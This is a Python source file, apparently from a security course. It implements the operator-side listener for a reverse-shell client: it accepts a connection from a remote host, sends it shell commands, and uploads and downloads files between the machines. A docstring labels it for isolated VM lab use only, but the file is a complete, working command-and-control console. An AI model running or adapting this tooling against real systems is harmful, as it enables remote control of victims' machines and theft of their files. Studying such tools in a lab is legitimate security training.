"""
⚠️  FOR EDUCATIONAL USE ONLY — ISOLATED VM LAB
Listener for the educational reverse-shell client.
Use only with VMs you own, on 127.0.0.1 or a Host-Only adapter.
Deploying this against real systems is illegal.
"""

import base64
import json
import os
import socket


class Listener:
    def __init__(self, ip: str, port: int):
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((ip, port))
        listener.listen(1)
        print(f"[+] Listening on {ip}:{port} ...")
        self.connection, address = listener.accept()
        print(f"[+] Connection established from {address}")

    # ---------- framing ----------
    def safe_send(self, data):
        json_data = json.dumps(data).encode("utf-8")
        self.connection.sendall(len(json_data).to_bytes(4, "big") + json_data)

    def _recv_exact(self, length: int) -> bytes:
        chunks = bytearray()
        while len(chunks) < length:
            chunk = self.connection.recv(length - len(chunks))
            if not chunk:
                raise ConnectionError("Connection closed before full message arrived.")
            chunks.extend(chunk)
        return bytes(chunks)

    def safe_receive(self):
        raw_length = self._recv_exact(4)
        msg_length = int.from_bytes(raw_length, "big")
        return json.loads(self._recv_exact(msg_length).decode("utf-8"))

    # ---------- files ----------
    def write_file(self, path: str, content_b64: str) -> str:
        with open(path, "wb") as f:
            f.write(base64.b64decode(content_b64))
        return f"[+] Downloaded: {path}"

    def read_file(self, path: str) -> str:
        with open(path, "rb") as f:
            return base64.b64encode(f.read()).decode("utf-8")

    # ---------- commands ----------
    def execute_commands(self, command: list) -> str:
        # "exit" يُغلق الاتصال قبل الإرسال
        if command[0] == "exit":
            self.safe_send("exit")
            self.connection.close()
            raise SystemExit(0)

        self.safe_send(command)  # قائمة، والـ client سيتعامل معها
        return self.safe_receive()

    # ---------- main loop ----------
    def run(self):
        while True:
            try:
                raw_cmd = input(">> ").strip()
                if not raw_cmd:
                    continue

                command = raw_cmd.split(" ")

                if command[0] == "upload":
                    if len(command) < 2:
                        print("[-] Usage: upload <local_path>")
                        continue
                    command.append(self.read_file(command[1]))

                elif command[0] == "download":
                    if len(command) < 2:
                        print("[-] Usage: download <remote_path>")
                        continue

                result = self.execute_commands(command)

                if command[0] == "download":
                    result = self.write_file(command[1], result)

                print(result)

            except FileNotFoundError:
                print("[-] File not found on local machine.")
            except ConnectionError as exc:
                print(f"[-] Connection error: {exc}")
                break
            except KeyboardInterrupt:
                print("\n[!] Closing listener.")
                try:
                    self.connection.close()
                except Exception:
                    pass
                break
            except SystemExit:
                raise


if __name__ == "__main__":
    HOST = os.environ.get("LAB_HOST", "127.0.0.1")
    PORT = int(os.environ.get("LAB_PORT", "4444"))
    Listener(HOST, PORT).run()